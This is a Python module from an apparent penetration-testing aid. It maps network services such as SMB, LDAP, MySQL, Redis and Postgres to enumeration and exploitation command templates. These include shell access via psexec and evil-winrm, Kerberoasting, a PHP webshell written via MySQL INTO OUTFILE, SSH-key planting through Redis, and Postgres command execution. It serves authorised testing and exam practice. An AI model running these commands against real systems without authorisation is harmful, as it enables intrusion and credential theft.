"""Protocol-specific enumeration knowledge.

Workflow: searchmap finds services + CVEs, then hands off to nxc_plus for
protocol enumeration. nxc_plus covers smb/ssh/ldap/ftp/wmi/winrm/rdp/vnc/
mssql/nfs with auto-enum, credential reuse, and AD enrichment. Steps here
either run nxc_plus or fill the gaps it doesn't cover (HTTP, DNS, SNMP,
Kerberos, Redis, Rsync, Postgres).

The first 4 unauthenticated steps are shown by default per service.
``look_for`` tells the operator what matters AND what to do with it.
"""
from __future__ import annotations
from ..core.models import EnumStep, Service

_ALIAS = {
    "microsoft-ds": "smb", "netbios-ssn": "smb", "ms-sql-s": "mssql", "ms-sql": "mssql",
    "ms-wbt-server": "rdp", "mariadb": "mysql", "domain": "dns", "smtps": "smtp",
    "submission": "smtp", "imaps": "imap", "ldapssl": "ldap", "globalcatldap": "ldap",
    "globalcatldapssl": "ldap", "wsman": "winrm", "wsmans": "winrm",
    "kpasswd": "kerberos", "kerberos-sec": "kerberos", "msrpc": "rpc",
}
_PORT = {
    21: "ftp", 22: "ssh", 23: "telnet", 25: "smtp", 53: "dns", 88: "kerberos",
    110: "pop3", 111: "nfs", 135: "rpc", 139: "smb", 143: "imap", 161: "snmp",
    389: "ldap", 443: "http", 445: "smb", 636: "ldap", 873: "rsync",
    1433: "mssql", 2049: "nfs", 3268: "ldap", 3306: "mysql", 3389: "rdp",
    5432: "postgres", 5900: "vnc", 5985: "winrm", 5986: "winrm", 6379: "redis",
    47001: "winrm",
}
_WEB_PORTS = {80, 443, 8080, 8443, 8000, 8888, 8081, 7001, 7443, 9090, 9443, 3000}


_PORT_WINS = {5985: "winrm", 5986: "winrm", 47001: "winrm"}   # nmap names these "http"


def protocol_key(svc: Service) -> str:
    n = svc.name.lower()
    # WinRM answers as Microsoft HTTPAPI, so nmap calls it http and the http
    # steps (feroxbuster, vhosts) are noise there. The port is the truth.
    if svc.port in _PORT_WINS:
        return _PORT_WINS[svc.port]
    if n in _ALIAS:
        return _ALIAS[n]
    for key in STEPS:
        if key in n:
            return key
    if svc.port in _PORT:
        return _PORT[svc.port]
    if svc.port in _WEB_PORTS or "http" in n:
        return "http"
    if "mariadb" in svc.banner.lower():
        return "mysql"
    return ""


def S(what, cmd, why="", look_for="", needs_creds=False, exam_safe=True):
    return EnumStep(what=what, command=cmd, why=why, look_for=look_for,
                    needs_creds=needs_creds, exam_safe=exam_safe)


STEPS: dict[str, list[EnumStep]] = {

 # ── SMB (139/445) — nxc_plus handles null/guest/shares/SAM/LSA/GPP ──
 "smb": [
    S("full protocol recon",
      "nxc_plus -t {ip}",
      "nxc_plus runs nmap + null session + guest + anonymous shares + signing + OS in one shot",
      "shares, users, domain, signing:False → relay; open ports → per-port hints"),
    S("SMB vuln scripts (MS17-010, MS08-067, MS09-050)",
      "nmap -p445 --script 'smb-vuln*' {ip}",
      "unpatched 2008/2012/Win7 = instant SYSTEM shell",
      "VULNERABLE → searchsploit the MS number; feed the -oX file to searchmap --xml and it becomes a confirmed finding"),
    S("nxc vuln checks (no creds needed)",
      "nxc smb {ip} -u '' -p '' -M ms17-010 | tee nxc.txt ; nxc smb {ip} -u '' -p '' -M smbghost | tee -a nxc.txt",
      "nxc tests for the bug itself; the first line also shows OS build, SMBv1 and signing",
      "VULNERABLE → re-run searchmap with --nxc nxc.txt and it becomes a finding"),
    S("manual share browse",
      "smbclient -N -L //{ip}",
      "quick interactive share listing without full nxc_plus run",
      "non-default shares → smbclient //{ip}/SHARE -N to browse"),
    S("enum4linux-ng depth",
      "enum4linux-ng -A {ip}",
      "deeper null-session enum: users, groups, password policy, OS, printers",
      "usernames → users.txt for spray/roast; password policy → safe spray count"),
    S("credentialed auto-enum",
      "nxc_plus -t {ip} -u USER -p PASS",
      "auto-pulls shares + users + SAM/LSA + GPP + logged-on + pass-pol + delegation on a DC",
      "Pwn3d! → SAM hashes, LSA secrets, pivot subnets; DC → Kerberoast + AS-REP roast",
      needs_creds=True),
    S("psexec SYSTEM shell",
      "impacket-psexec USER:PASS@{ip}",
      "local admin → SYSTEM shell via service install",
      "SYSTEM prompt → grab flags, dump more creds",
      needs_creds=True),
 ],

 # ── LDAP (389/636/3268) — nxc_plus handles AD enrichment with creds ──
 "ldap": [
    S("anonymous bind + base DN",
      "ldapsearch -x -H ldap://{ip} -s base namingContexts",
      "RootDSE is usually world-readable; reveals base DN + domain functional level",
      "defaultNamingContext → use as base for deeper LDAP queries"),
    S("nxc_plus recon",
      "nxc_plus -t {ip}",
      "probes LDAP along with all other protocols; with creds does Kerberoast/AS-REP/BloodHound/delegation",
      "users, shares, domain info, DC detection"),
    S("AS-REP roast (no creds)",
      "impacket-GetNPUsers DOMAIN/ -usersfile users.txt -dc-ip {ip} -no-pass",
      "accounts without Kerberos pre-auth yield offline-crackable hashes",
      "$krb5asrep$ hashes → hashcat -m 18200 or john --format=krb5asrep"),
    S("credentialed AD enum",
      "nxc_plus -t {ip} -u USER -p PASS",
      "with creds on a DC: auto-runs Kerberoast, AS-REP roast, BloodHound, delegation, SYSVOL GPP hunt",
      "kerberoastable SPNs, roastable accounts, delegation misconfigs, PRIME TARGETS",
      needs_creds=True),
    S("Kerberoast + crack",
      "impacket-GetUserSPNs DOMAIN/USER:PASS -dc-ip {ip} -request -outputfile kerb.hash",
      "service accounts with SPNs → crackable TGS tickets (often weak passwords)",
      "$krb5tgs$ hashes → john --format=krb5tgs kerb.hash --wordlist=/usr/share/wordlists/rockyou.txt",
      needs_creds=True),
    S("BloodHound collection",
      "bloodhound-python -c all -u USER -p PASS -d DOMAIN -ns {ip}",
      "maps every path to Domain Admin — the AD attack roadmap",
      ".json files → import into BloodHound → Shortest Path to DA",
      needs_creds=True),
 ],

 # ── Kerberos (88) — nxc_plus doesn't cover user enum ────────────────
 "kerberos": [
    S("user enumeration",
      "kerbrute userenum /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -d DOMAIN --dc {ip}",
      "valid usernames via Kerberos pre-auth — fast, no lockout, no creds needed",
      "VALID usernames → users.txt for AS-REP roast + password spray"),
    S("AS-REP roast (no creds)",
      "impacket-GetNPUsers DOMAIN/ -usersfile users.txt -dc-ip {ip} -no-pass",
      "accounts without pre-auth → offline-crackable hashes without any credentials",
      "$krb5asrep$ hashes → hashcat -m 18200"),
    S("nxc_plus with creds (full AD)",
      "nxc_plus -t {ip} -u USER -p PASS",
      "once you have creds, nxc_plus auto-runs all AD enrichment on the DC",
      "Kerberoast, delegation, SYSVOL GPP, BloodHound, SAM/LSA, credential reuse",
      needs_creds=True),
 ],

 # ── RPC (135) — nxc_plus covers WMI with creds ─────────────────────
 "rpc": [
    S("null-session user enum",
      "rpcclient -U '' -N {ip} -c 'enumdomusers; enumdomgroups; getdompwinfo'",
      "Windows RPC null session often leaks the full user list and password policy",
      "usernames + RIDs → users.txt; password policy → spray threshold"),
    S("RPC endpoint dump",
      "impacket-rpcdump {ip} | grep -i ncacn",
      "lists available RPC interfaces — reveals what services are running",
      "interface UUIDs → identify print spooler, DCOM, task scheduler"),
    S("wmiexec (admin)",
      "impacket-wmiexec DOMAIN/USER:PASS@{ip}",
      "DCOM-based shell — quieter than psexec, no service install",
      "semi-interactive shell → whoami, run privesc checks",
      needs_creds=True),
 ],

 # ── HTTP (80/443/etc) — nxc_plus doesn't cover web enum ────────────
 "http": [
    S("quick recon",
      "curl -sI {url}/ ; curl -s {url}/robots.txt ; curl -s {url}/.git/HEAD",
      "headers reveal tech stack; robots.txt and exposed .git are free intel",
      "Server/X-Powered-By → product version; disallowed paths → enumerate them; ref: → .git/HEAD = source leak"),
    S("whatweb fingerprint",
      "whatweb -a3 {url}",
      "identifies CMS, framework, version for targeted CVE lookup",
      "product+version → searchmap research 'product version'"),
    S("directory brute-force",
      "feroxbuster -u {url} -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,asp,aspx,txt,html,bak",
      "hidden endpoints, admin panels, upload forms are the typical web foothold",
      "200/301/403 on admin, upload, backup, config, api → open in browser"),
    S("nikto scan",
      "nikto -h {url}",
      "checks ~7000 known misconfigs, default files, and outdated software fast",
      "OSVDB entries, default pages, interesting files → investigate each hit",
      exam_safe=False),
    S("vhost discovery",
      "ffuf -u {url}/ -H 'Host: FUZZ.DOMAIN' -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 0",
      "name-based vhosts hide separate apps on the same IP",
      "responses with different size/status than default → new attack surface"),
 ],

 # ── SSH (22) — nxc_plus handles cred testing ────────────────────────
 "ssh": [
    S("banner + auth methods",
      "ssh -v {ip} 2>&1 | grep -iE 'remote software|auth.*continue'",
      "version drives CVE lookup; allowed auth methods narrow your approach",
      "OpenSSH version → searchmap cve; 'password' in auth → spray-worthy"),
    S("nxc_plus cred test",
      "nxc_plus -t {ip} -u USER -p PASS --protocols ssh",
      "tests SSH creds alongside all other protocols in one run",
      "[+] success → ssh USER@{ip} for shell",
      needs_creds=True),
 ],

 # ── FTP (21) — nxc_plus handles cred testing ────────────────────────
 "ftp": [
    S("anonymous login + write test",
      "ftp {ip}   # user: anonymous  pass: anything",
      "anonymous FTP is very common and sometimes writable",
      "230 login → 'ls', 'put test.txt' (writable = webshell if web root)"),
    S("download everything",
      "wget -m --no-passive ftp://anonymous:anonymous@{ip}/",
      "pull all files for offline review — faster than browsing",
      "web source, config files, scripts, .htpasswd, database dumps"),
 ],

 # ── MSSQL (1433) — nxc_plus handles cred testing ────────────────────
 "mssql": [
    S("nxc_plus cred test",
      "nxc_plus -t {ip} --protocols mssql",
      "tests sa:blank and any creds you give it; nxc_plus shows version + suggests mssqlclient",
      "[+] success → impacket-mssqlclient for interactive SQL shell"),
    S("default sa login",
      "impacket-mssqlclient sa@{ip} -windows-auth",
      "sa with blank/default password is common on dev/lab instances",
      "SQL> prompt → enable_xp_cmdshell, then xp_cmdshell whoami"),
    S("xp_cmdshell RCE (sysadmin)",
      "impacket-mssqlclient USER:PASS@{ip} -windows-auth",
      "sysadmin role → enable_xp_cmdshell → arbitrary OS commands",
      "xp_cmdshell whoami → nt authority\\system = game over",
      needs_creds=True),
 ],

 # ── MySQL / MariaDB (3306) ──────────────────────────────────────────
 "mysql": [
    S("root blank password",
      "mysql --skip-ssl -h {ip} -u root",
      "blank root password is very common on lab/dev MySQL and MariaDB instances; "
      "--skip-ssl because the MariaDB 11 client refuses old servers with a TLS error that looks like a bad password",
      "mysql> prompt → SELECT version(); SHOW GRANTS; SHOW DATABASES;"),
    S("default credential pairs",
      "hydra -C /usr/share/seclists/Passwords/Default-Credentials/mysql-betterdefaultpasslist.txt -I mysql://{ip}",
      "default user:pass combos before any wordlist - root:root, root:toor and the vendor defaults in one short run",
      "[3306][mysql] host: ... login: root password: ... → mysql --skip-ssl -h {ip} -u root -p"),
    S("enumerate via auth",
      "mysql --skip-ssl -h {ip} -u USER -pPASS -e 'SELECT version(); SHOW GRANTS; SHOW DATABASES;'",
      "FILE privilege → read/write server files → potential webshell via INTO OUTFILE",
      "FILE in GRANTS → SELECT '<?php system($_GET[\"c\"]); ?>' INTO OUTFILE '/var/www/html/cmd.php'",
      needs_creds=True),
    S("UDF privesc check",
      "mysql --skip-ssl -h {ip} -u USER -pPASS -e \"SELECT * FROM mysql.func; SHOW VARIABLES LIKE 'plugin_dir'; SHOW VARIABLES LIKE 'secure_file_priv';\"",
      "user-defined functions can escalate to OS command execution",
      "writable plugin_dir + no secure_file_priv → UDF exploit for RCE",
      needs_creds=True),
 ],

 # ── RDP (3389) — nxc_plus handles cred testing ─────────────────────
 "rdp": [
    S("nxc_plus cred test",
      "nxc_plus -t {ip} -u USER -p PASS --protocols rdp",
      "tests RDP creds; Pwn3d! = admin, valid = GUI access",
      "[+] → xfreerdp3 for desktop"),
    S("BlueKeep check",
      "nmap -p3389 --script rdp-vuln-ms12-020 {ip}",
      "unauth RCE on unpatched 2008/Win7 — rare now but instant win",
      "VULNERABLE → searchsploit bluekeep / CVE-2019-0708"),
    S("connect with GUI",
      "xfreerdp3 /v:{ip} /u:USER /p:PASS /d:DOMAIN /cert:ignore /dynamic-resolution +clipboard /drive:share,/tmp",
      "GUI access — check Desktop, Documents, browser creds, installed apps",
      "files on desktop, saved passwords, running services, scheduled tasks",
      needs_creds=True),
 ],

 # ── WinRM (5985/5986) — nxc_plus handles cred testing ──────────────
 "winrm": [
    S("nxc_plus cred test",
      "nxc_plus -t {ip} -u USER -p PASS --protocols winrm",
      "WinRM + valid creds = interactive PowerShell shell",
      "Pwn3d! → evil-winrm for shell",
      needs_creds=True),
    S("evil-winrm shell",
      "evil-winrm -i {ip} -u USER -p PASS",
      "turn valid WinRM creds into a PowerShell session with upload/download",
      "PS> prompt → whoami /priv, upload winpeas, check for privesc",
      needs_creds=True),
 ],

 # ── DNS (53) — nxc_plus doesn't cover DNS ───────────────────────────
 "dns": [
    S("zone transfer",
      "dig axfr @{ip} DOMAIN",
      "misconfigured AXFR leaks the entire zone — subdomains, internal hosts",
      "full record dump → new IPs to scan, internal naming patterns"),
    S("reverse lookup sweep",
      "dnsrecon -r SUBNET/24 -n {ip}",
      "PTR records reveal internal hostnames nmap didn't name",
      "hostname→IP mappings → add new targets, spot naming conventions"),
 ],

 # ── SMTP (25) — nxc_plus doesn't cover SMTP ────────────────────────
 "smtp": [
    S("user enumeration",
      "smtp-user-enum -M RCPT -U /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -t {ip}",
      "valid mailboxes = valid domain usernames for spraying",
      "250 OK for valid users → save to users.txt for spray/login attempts"),
    S("open relay test",
      "nmap -p25 --script smtp-open-relay {ip}",
      "relay = send phishing email from a trusted mail server",
      "relay allowed → phishing vector or internal email delivery"),
 ],

 # ── SNMP (161) — nxc_plus doesn't cover SNMP ───────────────────────
 "snmp": [
    S("community string brute",
      "onesixtyone {ip} -c /usr/share/seclists/Discovery/SNMP/snmp-onesixtyone.txt",
      "find valid community strings beyond default 'public'",
      "valid strings → use with snmpwalk for full data dump"),
    S("full SNMP walk",
      "snmpwalk -v2c -c public {ip} NET-SNMP-EXTEND-MIB::nsExtendOutputFull",
      "processes, users, installed software, network config, sometimes creds",
      "running processes → spot vulnerable services; user accounts → spray targets"),
    S("snmp-check (friendlier output)",
      "snmp-check {ip}",
      "formats users, processes, shares, routes, interfaces in one readable shot",
      "user accounts, running services, network info, storage mounts"),
 ],

 # ── NFS (111/2049) — nxc_plus handles NFS cred testing ─────────────
 "nfs": [
    S("list exports",
      "showmount -e {ip}",
      "world-readable NFS exports often contain SSH keys, configs, source code",
      "export paths → especially /home (SSH keys), /var/backups, /opt"),
    S("mount + browse",
      "mkdir /tmp/nfs-{ip} && mount -t nfs {ip}:SHARE /tmp/nfs-{ip}",
      "mount the export and search for credentials and keys",
      ".ssh/id_rsa, .bash_history, config files, /etc/shadow if no_root_squash"),
 ],

 # ── Redis (6379) — nxc_plus doesn't cover Redis ────────────────────
 "redis": [
    S("unauthenticated access",
      "redis-cli -h {ip} INFO server",
      "Redis is often exposed without authentication — full read/write access",
      "redis_version, connected → try CONFIG GET dir; KEYS *; GET interesting-key"),
    S("SSH key write",
      "redis-cli -h {ip}  # then: CONFIG SET dir /var/lib/redis/.ssh; CONFIG SET dbfilename authorized_keys; SET x '\\n\\nssh-rsa YOUR_KEY\\n\\n'; SAVE",
      "writable .ssh dir + Redis = plant your SSH key for shell access",
      "OK on each command → ssh -i key redis@{ip}"),
 ],

 # ── Rsync (873) — nxc_plus doesn't cover Rsync ─────────────────────
 "rsync": [
    S("list modules",
      "rsync --list-only rsync://{ip}/",
      "anonymous rsync modules may expose entire file trees",
      "module names → rsync --list-only rsync://{ip}/MODULE/ to browse"),
    S("download module contents",
      "rsync -av rsync://{ip}/MODULE ./rsync-loot/",
      "pull all files from readable modules for offline review",
      "configs, source code, SSH keys, database files, creds"),
 ],

 # ── Postgres (5432) — nxc_plus doesn't cover Postgres ──────────────
 "postgres": [
    S("default login",
      "psql -h {ip} -U postgres",
      "postgres/postgres is common; pg_hba.conf may allow trust auth (no password)",
      "psql prompt → \\du for roles, \\l for databases, check superuser status"),
    S("file read + RCE (superuser)",
      "psql -h {ip} -U USER -c \"COPY (SELECT '') TO PROGRAM 'id';\"",
      "superuser role → arbitrary command execution via COPY TO PROGRAM",
      "command output = RCE confirmed → reverse shell",
      needs_creds=True),
 ],

 # ── Single-step protocols ───────────────────────────────────────────
 "pop3": [S("banner grab", "nc {ip} 110", "version for CVE lookup + try reused creds from other services", "+OK banner, product/version")],
 "imap": [S("banner grab", "nc {ip} 143", "version for CVE lookup + try reused creds from other services", "* OK banner, product/version")],
 "telnet": [S("banner + default creds", "telnet {ip}", "cleartext protocol; always try admin:admin, root:root, default creds first", "login prompt → try defaults, check banner for product version")],
 "vnc": [S("nxc_plus cred test", "nxc_plus -t {ip} --protocols vnc", "VNC often has no password or a weak one", "no-auth = free GUI → vncviewer {ip}")],
}


def build_steps(svc: Service, *, has_creds: bool = False, lab: bool = False) -> list[EnumStep]:
    key = protocol_key(svc)
    out = []
    for st in STEPS.get(key, []):
        if st.needs_creds and not has_creds:
            continue
        if not st.exam_safe and not lab:
            continue
        cmd = (st.command.replace("{ip}", svc.host_ip or "TARGET")
                         .replace("{port}", str(svc.port))
                         .replace("{url}", f"{'https' if svc.port in (443, 8443, 9443, 7443) else 'http'}://{svc.host_ip or 'TARGET'}:{svc.port}"))
        out.append(EnumStep(st.what, cmd, st.why, st.look_for, st.needs_creds, st.exam_safe))
    return out
